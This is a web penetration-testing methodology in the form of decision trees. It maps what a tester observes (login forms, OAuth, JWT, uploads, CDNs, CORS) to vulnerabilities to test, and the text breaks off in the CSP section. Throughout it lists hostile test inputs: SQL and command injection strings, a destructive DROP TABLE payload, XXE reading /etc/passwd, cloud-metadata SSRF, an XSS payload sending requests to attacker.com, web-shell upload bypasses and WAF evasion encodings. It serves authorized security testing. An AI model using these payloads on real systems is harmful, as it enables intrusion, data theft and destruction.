# The Master Attack Flow

> A "choose your own adventure" methodology for web application penetration testing. Follow the decision trees to identify which vulnerabilities to test based on what you observe. Every path leads to specific methodologies and cheatsheets in this repository.

---

## 📋 Table of Contents

- [How to Use This Flow](#how-to-use-this-flow)
- [Phase 1: Initial Reconnaissance](#phase-1-initial-reconnaissance)
- [Phase 2: Authentication & Session Attacks](#phase-2-authentication--session-attacks)
- [Phase 3: Input-Based Attacks](#phase-3-input-based-attacks)
- [Phase 4: Functionality-Based Attacks](#phase-4-functionality-based-attacks)
- [Phase 5: Infrastructure & Protocol Attacks](#phase-5-infrastructure--protocol-attacks)
- [Phase 6: Client-Side Attacks](#phase-6-client-side-attacks)
- [Phase 7: Chaining Vulnerabilities](#phase-7-chaining-vulnerabilities)
- [Quick Reference Matrix](#quick-reference-matrix)

---

## 🧭 How to Use This Flow

### The Decision Tree Format

Each section presents a scenario you might encounter during testing. Follow the branches:

```
┌─────────────────────────┐
│   WHAT DO YOU SEE?      │
│                         │
│   [Observation]         │
└────────────┬────────────┘
             │
    ┌────────┴────────┐
    ▼                 ▼
┌────────┐     ┌────────────┐
│ YES →  │     │ NO → Move  │
│ Test:  │     │ to next    │
│ [Vuln] │     │ section    │
└────────┘     └────────────┘
```

### Icons Guide

| Icon | Meaning |
|:---:|:---|
| 🔴 | Critical — test immediately |
| 🟠 | High priority |
| 🟡 | Medium priority |
| 🟢 | Low priority / situational |
| 📋 | Checklist item |
| 🔗 | Links to methodology |
| ⚡ | Quick win potential |

### Before You Begin

**Prerequisites:**
- [ ] Target is in scope for your bug bounty program
- [ ] You have explicit written authorization to test
- [ ] Reconnaissance is complete (subdomains mapped, live hosts identified)
- [ ] Technology stack is identified (use `resources/cheatsheets/web-penetration.md`)

> **Reference:** Use [[Getting Started Guide for Bug Hunters]] to set up your environment before following this flow.

---

## 🔍 Phase 1: Initial Reconnaissance

> Before diving into specific attacks, map the application's surface area.

### Decision Tree: What Type of Application Is This?

```
┌─────────────────────────────────────────────────────────────┐
│           INITIAL APPLICATION ASSESSMENT                     │
│           "What am I looking at?"                            │
└─────────────────────────────────────────────────────────────┘
                            │
        ┌───────────────────┼───────────────────┐
        ▼                   ▼                   ▼
┌───────────────┐   ┌───────────────┐   ┌───────────────┐
│ Modern SPA?   │   │ Traditional   │   │ API-Only      │
│ (React, Vue,  │   │ Server-Render │   │ Backend?      │
│  Angular)     │   │ (PHP, .NET,   │   │ (REST,        │
│               │   │  Rails)       │   │  GraphQL)     │
└───────┬───────┘   └───────┬───────┘   └───────┬───────┘
        │                   │                   │
        ▼                   ▼                   ▼
┌───────────────┐   ┌───────────────┐   ┌───────────────┐
│ Focus on:     │   │ Focus on:     │   │ Focus on:     │
│ • API calls   │   │ • Forms       │   │ • Endpoints   │
│ • JWT tokens  │   │ • Cookies     │   │ • Auth tokens │
│ • CORS        │   │ • Sessions    │   │ • Rate limits │
│ • CSP         │   │ • CSRF        │   │ • IDOR        │
└───────────────┘   └───────────────┘   └───────────────┘
```

### Reconnaissance Checklist

```
┌─────────────────────────────────────────────────────────────┐
│                   RECON CHECKLIST                            │
├─────────────────────────────────────────────────────────────┤
│ 📋 Crawl the application (use: Crawling and Fuzzing.md)     │
│ 📋 Identify all endpoints and parameters                    │
│ 📋 Map API routes (use: API Penetration.md)                 │
│ 📋 Check for GraphQL endpoint (use: GraphQL.md)             │
│ 📋 Identify tech stack (server, framework, CDN)             │
│ 📋 Check for hidden vhosts (use: VHost.md)                  │
│ 📋 Look for exposed .git, .env, config files                │
│ 📋 Check robots.txt, sitemap.xml for hidden paths           │
│ 📋 Review JavaScript files for endpoints and secrets        │
│ 📋 Test for broken links (use: Exploit Broken Links.md)     │
└─────────────────────────────────────────────────────────────┘
```

> **🔗 Start Here:** [[methodologies/web penetration/Crawling and Fuzzing]] — before attacking, know your target.

---

## 🔐 Phase 2: Authentication & Session Attacks

> Every application has authentication. These attacks exploit how users log in and stay logged in.

### Decision Tree: What Authentication Do You See?

```
┌─────────────────────────────────────────────────────────────┐
│              AUTHENTICATION OBSERVED                         │
└─────────────────────────────────────────────────────────────┘
                            │
        ┌───────────────────┼───────────────────┬───────────────────┐
        ▼                   ▼                   ▼                   ▼
┌───────────────┐   ┌───────────────┐   ┌───────────────┐   ┌───────────────┐
│ Login Form    │   │ OAuth / SSO   │   │ JWT Tokens    │   │ MFA / 2FA     │
│ (Email/       │   │ (Google,      │   │ (Bearer       │   │ (TOTP, SMS,   │
│  Password)    │   │  GitHub,      │   │  tokens)      │   │  Push)        │
│               │   │  SAML)        │   │               │   │               │
└───────┬───────┘   └───────┬───────┘   └───────┬───────┘   └───────┬───────┘
        │                   │                   │                   │
        ▼                   ▼                   ▼                   ▼
```

### 🔴 Path A: Login Form Detected

```
┌─────────────────────────────────────────────────────────────┐
│              LOGIN FORM → TEST FOR...                        │
├─────────────────────────────────────────────────────────────┤
│                                                              │
│  🔴 SQL INJECTION                                            │
│  └─ Test: ' OR 1=1-- -, '; DROP TABLE users;--              │
│  └─ 🔗 SQL Injection.md                                     │
│  └─ ⚡ Quick Win: Admin bypass with ' OR '1'='1              │
│                                                              │
│  🔴 BRUTE FORCE                                              │
│  └─ Test: Common passwords, username as password             │
│  └─ 🔗 Bruteforcing.md                                      │
│  └─ ⚡ Quick Win: admin:admin, test:test, guest:guest        │
│                                                              │
│  🟠 USERNAME ENUMERATION                                     │
│  └─ Test: Different error messages for user vs password      │
│  └─ Check: Response timing differences                      │
│  └─ Check: Password reset form reveals valid users           │
│                                                              │
│  🟠 NO SQL INJECTION                                         │
│  └─ Test: {"$gt":""}, {"$ne":null}                          │
│  └─ 🔗 NoSQL Injection Vulnerabilities.md (web technologies) │
│                                                              │
│  🟡 SESSION FIXATION                                         │
│  └─ Test: Does session token change after login?             │
│  └─ 🔗 Session Fixation.md                                  │
│                                                              │
│  🟡 HTTP PARAMETER POLLUTION                                 │
│  └─ Test: Duplicate parameters in login request              │
│  └─ 🔗 HTTP Parameter Pollution.md                           │
│                                                              │
│  🟢 RACE CONDITION ON LOGIN                                  │
│  └─ Test: Concurrent login requests                          │
│  └─ 🔗 Exploiting Race Conditions.md                         │
│                                                              │
└─────────────────────────────────────────────────────────────┘
```

**Attack Sequence for Login Forms:**

1. **First:** Test for SQL Injection (highest impact)
2. **Then:** Attempt brute force with common credentials
3. **Next:** Check for username enumeration
4. **Finally:** Test session handling after login

---

### 🟠 Path B: OAuth / SSO Detected

```
┌─────────────────────────────────────────────────────────────┐
│              OAUTH / SSO → TEST FOR...                       │
├─────────────────────────────────────────────────────────────┤
│                                                              │
│  🟠 REDIRECT URI MANIPULATION                                │
│  └─ Test: redirect_uri=https://attacker.com                  │
│  └─ Test: redirect_uri=https://target.com.attacker.com       │
│  └─ 🔗 OAuth.md (web penetration)                           │
│  └─ 🔗 OAuth Exploitation.md (web technologies)              │
│                                                              │
│  🟠 AUTHORIZATION CODE INJECTION                             │
│  └─ Test: Inject attacker's code into victim's flow          │
│  └─ 🔗 OAuth.md                                             │
│                                                              │
│  🟠 STATE PARAMETER MISSING                                  │
│  └─ Test: CSRF on OAuth authorization request               │
│  └─ 🔗 CSRF.md                                              │
│                                                              │
│  🟡 OPENID CONNECT MISCONFIGURATION                          │
│  └─ Test: ID token manipulation, alg:none                    │
│  └─ 🔗 Open ID Connect.md                                   │
│                                                              │
│  🟡 IMPLICIT GRANT EXPLOITATION                              │
│  └─ Test: Token leakage in URL fragments                    │
│  └─ 🔗 OAuth Exploitation.md                                │
│                                                              │
│  🟢 SCOPE ESCALATION                                         │
│  └─ Test: Add additional scopes to authorization request    │
│  └─ 🔗 OAuth.md                                             │
│                                                              │
└─────────────────────────────────────────────────────────────┘
```

---

### 🟠 Path C: JWT Tokens Detected

```
┌─────────────────────────────────────────────────────────────┐
│              JWT TOKENS → TEST FOR...                        │
├─────────────────────────────────────────────────────────────┤
│                                                              │
│  🟠 ALGORITHM CONFUSION                                      │
│  └─ Test: Change alg to "none", remove signature            │
│  └─ Test: Change RS256 to HS256, sign with public key       │
│  └─ 🔗 JWT.md                                               │
│                                                              │
│  🟠 SIGNATURE BYPASS                                         │
│  └─ Test: Empty signature, invalid signature                │
│  └─ 🔗 JWT.md                                               │
│                                                              │
│  🟠 KEY INJECTION                                            │
│  └─ Test: jwk header, jku header, kid injection             │
│  └─ 🔗 JWT.md                                               │
│                                                              │
│  🟡 TOKEN EXPIRY BYPASS                                      │
│  └─ Test: Modify exp claim, use expired tokens              │
│  └─ 🔗 JWT.md                                               │
│                                                              │
│  🟡 PRIVILEGE ESCALATION VIA CLAIMS                          │
│  └─ Test: Modify role, admin, scope claims                  │
│  └─ 🔗 JWT.md + IDOR.md                                     │
│                                                              │
└─────────────────────────────────────────────────────────────┘
```

---

### 🟡 Path D: MFA / 2FA Detected

```
┌─────────────────────────────────────────────────────────────┐
│              MFA / 2FA → TEST FOR...                         │
├─────────────────────────────────────────────────────────────┤
│                                                              │
│  🟠 MFA BYPASS VIA DIRECT ENDPOINT ACCESS                    │
│  └─ Test: Access /dashboard directly without MFA            │
│  └─ 🔗 MFA-2FA Exploitation.md                              │
│                                                              │
│  🟠 MFA BYPASS VIA RESPONSE MANIPULATION                     │
│  └─ Test: Change 2fa_required:true to false                 │
│  └─ 🔗 MFA-2FA Exploitation.md                              │
│                                                              │
│  🟡 MFA CODE BRUTE FORCE                                     │
│  └─ Test: 000000-999999 (if no rate limiting)               │
│  └─ 🔗 Bruteforcing.md + MFA-2FA Exploitation.md            │
│                                                              │
│  🟡 MFA FATIGUE / PUSH BOMBING                               │
│  └─ Test: Repeated push notifications                      │
│  └─ 🔗 MFA-2FA Exploitation.md                              │
│                                                              │
│  🟢 BACKUP CODE ENUMERATION                                  │
│  └─ Test: Predictable backup code format                    │
│  └─ 🔗 MFA-2FA Exploitation.md                              │
│                                                              │
└─────────────────────────────────────────────────────────────┘
```

---

## ⌨️ Phase 3: Input-Based Attacks

> Every input field is an opportunity. This is the largest attack surface in any application.

### Decision Tree: What Type of Input Do You See?

```
┌─────────────────────────────────────────────────────────────┐
│              INPUT TYPE OBSERVED                              │
└─────────────────────────────────────────────────────────────┘
                            │
        ┌───────────────────┼───────────────────┬───────────────────┐
        ▼                   ▼                   ▼                   ▼
┌───────────────┐   ┌───────────────┐   ┌───────────────┐   ┌───────────────┐
│ Search        │   │ User-         │   │ API Request   │   │ File Upload   │
│ Bar / Filter  │   │ Supplied Data │   │ Parameters    │   │ Function      │
│               │   │ (Profile,     │   │ (REST,        │   │               │
│               │   │  Comments,    │   │  GraphQL)     │   │               │
│               │   │  Posts)       │   │               │   │               │
└───────┬───────┘   └───────┬───────┘   └───────┬───────┘   └───────┬───────┘
        │                   │                   │                   │
        ▼                   ▼                   ▼                   ▼
```

### 🔴 Path A: Search Bar / Filter → Injection Attacks

```
┌─────────────────────────────────────────────────────────────┐
│         SEARCH / FILTER INPUT → TEST FOR...                  │
├─────────────────────────────────────────────────────────────┤
│                                                              │
│  🔴 SQL INJECTION                                            │
│  └─ Test: ' OR 1=1-- -, ' UNION SELECT 1,2,3--              │
│  └─ 🔗 SQL Injection.md                                     │
│  └─ ⚡ Quick Win: Look for database errors                   │
│                                                              │
│  🔴 XSS (REFLECTED)                                          │
│  └─ Test: <script>alert(1)</script>                         │
│  └─ Test: "><img src=x onerror=alert(1)>                     │
│  └─ 🔗 xss.md                                               │
│  └─ ⚡ Quick Win: Search term reflected in page?             │
│                                                              │
│  🟠 COMMAND INJECTION                                        │
│  └─ Test: ; id, | whoami, $(whoami)                         │
│  └─ 🔗 Injection Exploitation.md                            │
│                                                              │
│  🟠 SSTI (TEMPLATE INJECTION)                                │
│  └─ Test: {{7*7}}, ${7*7}, <%= 7*7 %>                      │
│  └─ 🔗 SSTI.md                                              │
│  └─ ⚡ Quick Win: Math expressions evaluate?                 │
│                                                              │
│  🟡 LDAP INJECTION                                           │
│  └─ Test: *)(uid=*))(|(uid=*                                │
│  └─ 🔗 Injection Exploitation.md                            │
│                                                              │
│  🟡 XPATH INJECTION                                          │
│  └─ Test: ' or '1'='1, '] | //user[name/text()='            │
│  └─ 🔗 Injection Exploitation.md                            │
│                                                              │
└─────────────────────────────────────────────────────────────┘
```

**Differential Diagnosis for Search Bars:**

| If You See... | It Might Be... | Test This |
|:---|:---|:---|
| Database errors | SQL Injection | `' OR 1=1--` |
| Your input reflected in HTML | Reflected XSS | `<script>alert(1)</script>` |
| Math calculations executed | SSTI | `{{7*7}}` |
| System command output | Command Injection | `; whoami` |
| LDAP error messages | LDAP Injection | `*)(uid=*` |

---

### 🟠 Path B: User-Supplied Content → Stored Attacks

```
┌─────────────────────────────────────────────────────────────┐
│    USER CONTENT (PROFILE, COMMENTS, POSTS) → TEST FOR...    │
├─────────────────────────────────────────────────────────────┤
│                                                              │
│  🔴 STORED XSS                                               │
│  └─ Test: <script>alert(document.cookie)</script>           │
│  └─ Test: <img src=x onerror=fetch('https://attacker.com')> │
│  └─ 🔗 xss.md                                               │
│  └─ ⚡ Quick Win: Profile fields, comment sections           │
│                                                              │
│  🔴 SQL INJECTION (SECOND-ORDER)                             │
│  └─ Test: Inject in profile, triggers on admin panel        │
│  └─ 🔗 SQL Injection.md                                     │
│                                                              │
│  🟠 HTML INJECTION                                           │
│  └─ Test: <h1>Test</h1>, <a href="https://evil.com">Click   │
│  └─ 🔗 xss.md (if script tags blocked)                      │
│                                                              │
│  🟠 FILE UPLOAD IN COMMENTS (if attachments allowed)         │
│  └─ Test: Upload .php, .jsp, .asp as "image"               │
│  └─ 🔗 File Upload Vulnerabilities.md                       │
│                                                              │
│  🟡 CRLF INJECTION IN HEADERS (via user input)               │
│  └─ Test: %0d%0aSet-Cookie: session=attacker                │
│  └─ 🔗 CRLF Injection.md                                    │
│                                                              │
│  🟡 PROTOTYPE POLLUTION (if JavaScript-heavy app)            │
│  └─ Test: __proto__[isAdmin]=true                           │
│  └─ 🔗 Prototype Pollution.md                               │
│                                                              │
└─────────────────────────────────────────────────────────────┘
```

---

### 🟠 Path C: API Parameters → Object & Logic Attacks

```
┌─────────────────────────────────────────────────────────────┐
│         API PARAMETERS → TEST FOR...                         │
├─────────────────────────────────────────────────────────────┤
│                                                              │
│  🔴 IDOR (INSECURE DIRECT OBJECT REFERENCE)                  │
│  └─ Test: Change /user/123 → /user/124                      │
│  └─ Test: Change ?id=123 → ?id=124                          │
│  └─ 🔗 IDOR.md                                              │
│  └─ ⚡ Quick Win: Sequential IDs, UUIDs in URLs              │
│                                                              │
│  🟠 MASS ASSIGNMENT                                          │
│  └─ Test: Add "role":"admin" to user update request          │
│  └─ 🔗 API Penetration.md                                   │
│                                                              │
│  🟠 SSRF (if parameter contains URL)                         │
│  └─ Test: ?url=http://169.254.169.254/latest/meta-data      │
│  └─ Test: ?redirect=http://attacker.com                     │
│  └─ 🔗 SSRF.md                                              │
│                                                              │
│  🟡 XXE (if XML input accepted)                              │
│  └─ Test: <!ENTITY xxe SYSTEM "file:///etc/passwd">         │
│  └─ 🔗 XXE Vulnerabilities.md                               │
│                                                              │
│  🟡 GRAPHQL-SPECIFIC ATTACKS                                 │
│  └─ Test: Introspection query, batching, depth attacks      │
│  └─ 🔗 GraphQL.md                                           │
│                                                              │
│  🟡 RACE CONDITION (if state-changing endpoint)              │
│  └─ Test: Concurrent requests with same coupon code         │
│  └─ 🔗 Exploiting Race Conditions.md                        │
│                                                              │
└─────────────────────────────────────────────────────────────┘
```

---

### 🔴 Path D: File Upload → File-Based Attacks

```
┌─────────────────────────────────────────────────────────────┐
│         FILE UPLOAD FUNCTION → TEST FOR...                   │
├─────────────────────────────────────────────────────────────┤
│                                                              │
│  🔴 UNRESTRICTED FILE UPLOAD (RCE)                           │
│  └─ Test: Upload .php, .jsp, .aspx, .phtml, .php5          │
│  └─ Test: Double extension: file.php.jpg                    │
│  └─ Test: Null byte: file.php%00.jpg                         │
│  └─ 🔗 File Upload Vulnerabilities.md                       │
│  └─ ⚡ Quick Win: Web shell upload = immediate RCE           │
│                                                              │
│  🔴 XXE VIA FILE UPLOAD (if XML/SVG/DOCX accepted)           │
│  └─ Test: SVG with embedded XXE payload                     │
│  └─ Test: DOCX/XLSX XXE (Office Open XML)                   │
│  └─ 🔗 XXE Vulnerabilities.md                               │
│                                                              │
│  🟠 XSS VIA FILE UPLOAD                                      │
│  └─ Test: SVG with <script> tag, HTML file upload           │
│  └─ 🔗 xss.md                                               │
│                                                              │
│  🟠 SSRF VIA FILE UPLOAD (if URL upload supported)           │
│  └─ Test: Upload from URL pointing to internal services     │
│  └─ 🔗 SSRF.md                                              │
│                                                              │
│  🟡 IMAGETRAGICK / GHOSTSCRIPT RCE                           │
│  └─ Test: Malicious image with ImageMagick payloads         │
│  └─ 🔗 File Upload Vulnerabilities.md                       │
│                                                              │
│  🟡 ZIP SLIP / PATH TRAVERSAL IN ARCHIVE                     │
│  └─ Test: Zip file with ../../../etc/passwd entry           │
│  └─ 🔗 LFI and RFI.md                                       │
│                                                              │
└─────────────────────────────────────────────────────────────┘
```

**File Upload Bypass Cheatsheet:**

| Restriction | Bypass Technique |
|:---|:---|
| Extension blacklist | Try: .php5, .phtml, .pht, .php., .PhP, .pHp |
| MIME type check | Change Content-Type: image/jpeg → text/php |
| Content validation | Add GIF89a; header before PHP code |
| Image-only check | Create polyglot image/webshell with exiftool |
| Server renames file | Check for LFI to include uploaded file |

---

## ⚙️ Phase 4: Functionality-Based Attacks

> Beyond inputs, application functions themselves can be vulnerable.

### Decision Tree: What Functionality Do You See?

```
┌─────────────────────────────────────────────────────────────┐
│           FUNCTIONALITY OBSERVED                              │
└─────────────────────────────────────────────────────────────┘
                            │
        ┌───────────────────┼───────────────────┬───────────────────┐
        ▼                   ▼                   ▼                   ▼
┌───────────────┐   ┌───────────────┐   ┌───────────────┐   ┌───────────────┐
│ URL/Redirect  │   │ Email         │   │ Import/Export │   │ WebSocket     │
│ Parameters    │   │ Functionality │   │ Functionality │   │ Connections   │
│               │   │               │   │               │   │               │
└───────┬───────┘   └───────┬───────┘   └───────┬───────┘   └───────┬───────┘
        │                   │                   │                   │
        ▼                   ▼                   ▼                   ▼
```

### 🔴 Path A: URL / Redirect Parameters

```
┌─────────────────────────────────────────────────────────────┐
│    URL / REDIRECT PARAMETERS → TEST FOR...                   │
├─────────────────────────────────────────────────────────────┤
│                                                              │
│  🔴 SSRF (if parameter fetches URLs)                         │
│  └─ Test: Internal IPs, cloud metadata, localhost           │
│  └─ 🔗 SSRF.md                                              │
│                                                              │
│  🔴 OPEN REDIRECT                                            │
│  └─ Test: ?redirect=https://evil.com                        │
│  └─ Test: ?next=//evil.com, ?url=https:evil.com             │
│  └─ 🔗 Open Redirect.md                                     │
│                                                              │
│  🟠 LFI/RFI (if parameter includes files)                    │
│  └─ Test: ?page=../../../../etc/passwd                      │
│  └─ Test: ?page=https://evil.com/shell.php                  │
│  └─ 🔗 LFI and RFI.md                                       │
│                                                              │
│  🟡 DNS REBINDING (if URL is validated then used)            │
│  └─ Test: Domain that resolves to different IPs             │
│  └─ 🔗 DNS Rebinding.md                                     │
│                                                              │
│  🟡 HTTP PARAMETER POLLUTION                                 │
│  └─ Test: ?url=good.com&url=evil.com                         │
│  └─ 🔗 HTTP Parameter Pollution.md                           │
│                                                              │
└─────────────────────────────────────────────────────────────┘
```

---

### 🟡 Path B: Email Functionality

```
┌─────────────────────────────────────────────────────────────┐
│    EMAIL FUNCTIONALITY → TEST FOR...                         │
├─────────────────────────────────────────────────────────────┤
│                                                              │
│  🟠 EMAIL HEADER INJECTION                                   │
│  └─ Test: Bcc: victim@company.com in email field            │
│  └─ 🔗 Email Attacks.md                                     │
│                                                              │
│  🟠 EMAIL SPOOFING (if app sends emails on user's behalf)    │
│  └─ Test: From: CEO <ceo@company.com>                       │
│  └─ 🔗 Email Attacks.md                                     │
│                                                              │
│  🟡 SSRF IN EMAIL TEMPLATES (if external images fetched)     │
│  └─ Test: <img src="http://169.254.169.254/">               │
│  └─ 🔗 SSRF.md                                              │
│                                                              │
│  🟡 SSTI IN EMAIL TEMPLATES                                  │
│  └─ Test: {{7*7}} in email body or subject                  │
│  └─ 🔗 SSTI.md                                              │
│                                                              │
└─────────────────────────────────────────────────────────────┘
```

---

### 🟡 Path C: Import / Export Functionality

```
┌─────────────────────────────────────────────────────────────┐
│    IMPORT / EXPORT → TEST FOR...                             │
├─────────────────────────────────────────────────────────────┤
│                                                              │
│  🟠 XXE IN IMPORT (XML, DOCX, XLSX)                          │
│  └─ Test: Upload XML with external entity                   │
│  └─ 🔗 XXE Vulnerabilities.md                               │
│                                                              │
│  🟠 CSV/EXCEL FORMULA INJECTION                              │
│  └─ Test: =cmd|'/C calc'!A0 in exported CSV                 │
│  └─ 🔗 Injection Exploitation.md                            │
│                                                              │
│  🟡 DESERIALIZATION IN IMPORT (if serialized objects)        │
│  └─ Test: Malicious serialized Java/PHP/Python object       │
│  └─ 🔗 Deserialization.md                                   │
│                                                              │
│  🟡 IDOR IN EXPORT (export other users' data)                │
│  └─ Test: Change export ID parameter                        │
│  └─ 🔗 IDOR.md                                              │
│                                                              │
└─────────────────────────────────────────────────────────────┘
```

---

### 🟡 Path D: WebSocket Connections

```
┌─────────────────────────────────────────────────────────────┐
│    WEBSOCKET CONNECTIONS → TEST FOR...                       │
├─────────────────────────────────────────────────────────────┤
│                                                              │
│  🟠 CROSS-SITE WEBSOCKET HIJACKING                           │
│  └─ Test: No Origin validation, missing CSRF token          │
│  └─ 🔗 WebSocket Exploitation.md                            │
│                                                              │
│  🟠 UNAUTHORIZED MESSAGE MANIPULATION                        │
│  └─ Test: Modify message content to impersonate users       │
│  └─ 🔗 WebSocket Exploitation.md                            │
│                                                              │
│  🟡 IDOR IN WEBSOCKET MESSAGES                               │
│  └─ Test: Change user_id in WebSocket message               │
│  └─ 🔗 IDOR.md + WebSocket Exploitation.md                  │
│                                                              │
│  🟡 RACE CONDITION IN REAL-TIME APPS                         │
│  └─ Test: Rapid message sending for duplicate actions       │
│  └─ 🔗 Exploiting Race Conditions.md                        │
│                                                              │
└─────────────────────────────────────────────────────────────┘
```

---

## 🏗️ Phase 5: Infrastructure & Protocol Attacks

> Attacks that target the underlying infrastructure rather than application logic.

### Decision Tree: What Infrastructure Clues Do You See?

```
┌─────────────────────────────────────────────────────────────┐
│           INFRASTRUCTURE CLUES                               │
└─────────────────────────────────────────────────────────────┘
                            │
        ┌───────────────────┼───────────────────┬───────────────────┐
        ▼                   ▼                   ▼                   ▼
┌───────────────┐   ┌───────────────┐   ┌───────────────┐   ┌───────────────┐
│ CDN / WAF     │   │ Load Balancer │   │ Cache Headers │   │ Supply Chain  │
│ Detected      │   │ / Proxy       │   │ (Varnish,     │   │ (npm, pip,    │
│               │   │ Detected      │   │  CloudFront)  │   │  composer)    │
└───────┬───────┘   └───────┬───────┘   └───────┬───────┘   └───────┬───────┘
        │                   │                   │                   │
        ▼                   ▼                   ▼                   ▼
```

### 🔴 Path A: CDN / WAF Detected

```
┌─────────────────────────────────────────────────────────────┐
│    WAF/CDN PRESENT → TEST FOR...                             │
├─────────────────────────────────────────────────────────────┤
│                                                              │
│  🔴 WAF BYPASS TECHNIQUES                                    │
│  └─ Test: Encoding, obfuscation, fragmentation              │
│  └─ 🔗 WAF.md (web technologies)                            │
│                                                              │
│  🟠 ORIGIN IP DISCLOSURE                                     │
│  └─ Test: DNS history, certificate transparency, censys     │
│  └─ 🔗 WAF.md                                               │
│                                                              │
│  🟠 HTTP REQUEST SMUGGLING                                   │
│  └─ Test: CL.TE, TE.CL, TE.TE desync                        │
│  └─ 🔗 HTTP Request Smuggling.md                            │
│  └─ ⚡ Quick Win: If front-end/back-end mismatch             │
│                                                              │
│  🟡 WEB CACHE DECEPTION                                      │
│  └─ Test: /account.css → cached with sensitive content      │
│  └─ 🔗 Web Cache Deception.md                               │
│                                                              │
│  🟡 WEB CACHE POISONING                                      │
│  └─ Test: Unkeyed headers (X-Forwarded-Host)                │
│  └─ 🔗 Web Cache Deception.md                               │
│                                                              │
│  🟢 CSP BYPASS (if CSP header present)                       │
│  └─ Test: Script gadgets, JSONP endpoints, CDN whitelist    │
│  └─ 🔗 csp.md                                               │
│                                                              │
└─────────────────────────────────────────────────────────────┘
```

**WAF Bypass Quick Reference:**

| Technique | Example |
|:---|:---|
| Case variation | `<ScRiPt>alert(1)</sCrIpT>` |
| Encoding | `%3Cscript%3Ealert(1)%3C/script%3E` |
| Double URL encoding | `%253Cscript%253E` |
| Null bytes | `<scri%00pt>alert(1)</script>` |
| Fragmentation | Send headers in separate packets |
| HTTP Parameter Pollution | `?id=1&id=2` (bypasses WAF regex) |
| Alternative syntax | `` `id` `` instead of `;id` |

---

### 🟠 Path B: Load Balancer / Proxy Detected

```
┌─────────────────────────────────────────────────────────────┐
│    LOAD BALANCER → TEST FOR...                               │
├─────────────────────────────────────────────────────────────┤
│                                                              │
│  🔴 HTTP REQUEST SMUGGLING                                   │
│  └─ Test: CL.TE, TE.CL desync between LB and backend        │
│  └─ 🔗 HTTP Request Smuggling.md                            │
│                                                              │
│  🟠 HOST HEADER INJECTION                                    │
│  └─ Test: X-Forwarded-Host: evil.com                        │
│  └─ 🔗 header-injection.md                                  │
│                                                              │
│  🟡 PATH CONFUSION / ROUTING BYPASS                          │
│  └─ Test: /admin → //admin → /ADMIN → /;/admin              │
│  └─ 🔗 HTTP Request Smuggling.md                            │
│                                                              │
└─────────────────────────────────────────────────────────────┘
```

---

### 🟡 Path C: Cache Headers Detected

```
┌─────────────────────────────────────────────────────────────┐
│    CACHE HEADERS → TEST FOR...                               │
├─────────────────────────────────────────────────────────────┤
│                                                              │
│  🟠 WEB CACHE DECEPTION                                      │
│  └─ Test: /profile.css, /settings.json caching sensitive    │
│  └─ 🔗 Web Cache Deception.md                               │
│                                                              │
│  🟠 WEB CACHE POISONING                                      │
│  └─ Test: Unkeyed headers, fat GET requests                 │
│  └─ 🔗 Web Cache Deception.md                               │
│                                                              │
│  🟡 CLICKJACKING (if cache serves attacker's page)           │
│  └─ Test: Cache attacker content at victim URL              │
│  └─ 🔗 Clickjacking.md                                      │
│                                                              │
└─────────────────────────────────────────────────────────────┘
```

---

### 🟡 Path D: Supply Chain Clues

```
┌─────────────────────────────────────────────────────────────┐
│    SUPPLY CHAIN INDICATORS → TEST FOR...                     │
├─────────────────────────────────────────────────────────────┤
│                                                              │
│  🟠 DEPENDENCY CONFUSION                                     │
│  └─ Test: Internal package names → publish to public repo    │
│  └─ 🔗 Supply Chain Attack.md                               │
│                                                              │
│  🟠 EXPOSED SECRETS (GitHub, GitLab)                         │
│  └─ Test: Search repo for .env, credentials, API keys       │
│  └─ 🔗 GitHub Security.md + GitLab.md                       │
│                                                              │
│  🟡 CI/CD PIPELINE EXPLOITATION                              │
│  └─ Test: Exposed Jenkins, GitHub Actions injection         │
│  └─ 🔗 CI-CD Security.md + Jenkins.md                       │
│                                                              │
│  🟡 TYPOSQUATTING (if app uses public packages)              │
│  └─ Test: Look for packages with similar names              │
│  └─ 🔗 Supply Chain Attack.md                               │
│                                                              │
└─────────────────────────────────────────────────────────────┘
```

---

## 🖥️ Phase 6: Client-Side Attacks

> Attacks that target the user's browser rather than the server.

### Decision Tree: What Client-Side Behavior Do You See?

```
┌─────────────────────────────────────────────────────────────┐
│           CLIENT-SIDE BEHAVIOR                                │
└─────────────────────────────────────────────────────────────┘
                            │
        ┌───────────────────┼───────────────────┬───────────────────┐
        ▼                   ▼                   ▼                   ▼
┌───────────────┐   ┌───────────────┐   ┌───────────────┐   ┌───────────────┐
│ Cross-Origin  │   │ Frames /      │   │ CSP Header     │   │ JavaScript    │
│ Requests      │   │ Iframes       │   │ Present        │   │ Heavy App     │
│ (CORS)        │   │               │   │                │   │               │
└───────┬───────┘   └───────┬───────┘   └───────┬───────┘   └───────┬───────┘
        │                   │                   │                   │
        ▼                   ▼                   ▼                   ▼
```

### 🟠 Path A: Cross-Origin Requests (CORS)

```
┌─────────────────────────────────────────────────────────────┐
│    CORS → TEST FOR...                                        │
├─────────────────────────────────────────────────────────────┤
│                                                              │
│  🟠 ORIGIN REFLECTION                                        │
│  └─ Test: Origin: https://evil.com → reflected in ACAO      │
│  └─ 🔗 CORS.md                                              │
│                                                              │
│  🟠 NULL ORIGIN ALLOWED                                      │
│  └─ Test: Origin: null → ACAO: null                         │
│  └─ 🔗 CORS.md                                              │
│                                                              │
│  🟠 SUBDOMAIN ORIGIN BYPASS                                  │
│  └─ Test: Origin: https://evil.target.com                   │
│  └─ 🔗 CORS.md                                              │
│                                                              │
│  🟡 PREFLIGHT BYPASS                                         │
│  └─ Test: Simple request that doesn't trigger preflight     │
│  └─ 🔗 CORS.md                                              │
│                                                              │
└─────────────────────────────────────────────────────────────┘
```

---

### 🟡 Path B: Frames / Iframes

```
┌─────────────────────────────────────────────────────────────┐
│    FRAMES / IFRAMES → TEST FOR...                            │
├─────────────────────────────────────────────────────────────┤
│                                                              │
│  🟡 CLICKJACKING                                             │
│  └─ Test: Frame sensitive page, overlay transparent button │
│  └─ 🔗 Clickjacking.md                                      │
│                                                              │
│  🟡 TABNABBING                                               │
│  └─ Test: Open link with target="_blank", change opener URL │
│  └─ 🔗 Tabnabbing.md                                        │
│                                                              │
│  🟢 POSTMESSAGE MISCONFIGURATION                             │
│  └─ Test: Wildcard targetOrigin, missing origin check       │
│  └─ 🔗 xss.md (DOM-based XSS via postMessage)              │
│                                                              │
└─────────────────────────────────────────────────────────────┘
```

---

### 🟢 Path C: CSP Header Present

```
┌─────────────────────────────────────────────────────────────┐
│    CSP HEADER → TEST FOR...                                  │
├─────────────────────────────────────────────────────────────┤
│                                                              │
│  🟡 CSP BYPASS VIA CDN WHITELIST                             │
